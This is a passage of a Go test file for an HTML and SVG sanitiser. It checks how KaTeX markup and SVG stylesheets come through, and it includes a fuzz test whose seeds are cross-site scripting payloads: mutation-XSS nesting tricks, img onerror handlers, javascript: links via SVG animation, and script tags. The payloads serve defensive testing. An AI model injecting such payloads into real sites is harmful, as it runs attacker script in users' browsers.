		if !strings.Contains(out, good) {
			t.Fatalf("%s lost:\n%s", good, out)
		}
	}
	katex := `<span class="katex"><span class="katex-html" aria-hidden="true"><span class="base"><span class="strut" style="height:0.6644em;"></span><span class="mord mathnormal">x</span></span></span></span>`
	if got := Rendered(katex); got != katex {
		t.Fatalf("KaTeX markup changed:\n got %s\nwant %s", got, katex)
	}
}

func TestRendered_StylesHaveDiagramSubjects(t *testing.T) {
	const fragment = `<svg id="sample"><style>rect, circle { fill:rgb(1, 2, 3); stroke:url(#paint) }</style><rect/></svg>`
	out := Rendered(fragment)
	const scoped = `:where(svg#sample,svg#sample *):is(rect,circle){fill:rgb(1,2,3);stroke:url(#paint);}`
	if !strings.Contains(out, scoped) {
		t.Fatalf("stylesheet lacks its diagram scope: %s", out)
	}
	if again := Rendered(out); again != out {
		t.Fatalf("rescrubbing a fragment changed its stylesheet: %s", again)
	}
}

func TestRendered_KeepsKaTeXFractionOffsets(t *testing.T) {
	const box = `<span class="vlist"><span style="top:-3.23em;"><span class="frac-line" style="border-bottom-width:0.04em;"></span></span></span>`
	for _, class := range []string{"katex", "katex-display"} {
		fragment := `<span class="` + class + `">` + box + `</span>`
		if got := Rendered(fragment); got != fragment {
			t.Fatalf("%s fraction styles changed: %s", class, got)
		}
	}
}

// FuzzDocument holds the sanitiser to its promise on arbitrary markup:
// nothing that can run comes out. activeContent parses the output the way
// a browser does, so markup that only turns active on a second parse is
// caught too.
func FuzzDocument(f *testing.F) {
	for _, seed := range []string{
		`<svg><style>.a{fill:red}</style><a xlink:href="x"><text>t</text></a><foreignObject><div style="x"><p>l</p></div></foreignObject></svg>`,
		`<svg><title><style><img src=x onerror=alert(1)></style></title></svg>`,
		`<svg></p><style><a title="</style><img src onerror=alert(1)>">`,
		`<svg><desc><table><tr><td><script>alert(1)</script></td></tr></table></desc></svg>`,
		`<svg><foreignObject><math><mtext><mglyph><style><img src onerror=alert(1)></style></mglyph></mtext></math></foreignObject></svg>`,
		`<p>a <svg><set attributeName="href" to="javascript:alert(1)"/></svg> b</p><math><mi>x</mi></math>`,
		`<svg><a href="javascript:alert(1)"><animate attributeName=href /></a><script>alert(1)</script></svg>`,
		`<table><svg><tr><td><svg><p><style><!--</style><img src onerror=alert(1)>--></style>`,
		`<img style="width:10px">`,
		`<img src="a.png" srcset="a.png 2x">`,
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, in string) {
		out := Document(in)
		if found := activeContent(t, out); len(found) > 0 {
			t.Fatalf("active content survived: %v\nin:  %q\nout: %q", found, in, out)
		}
		if found := activeContent(t, Document(out)); len(found) > 0 {
			t.Fatalf("active content after a second pass: %v\nin: %q", found, in)
		}
	})
}
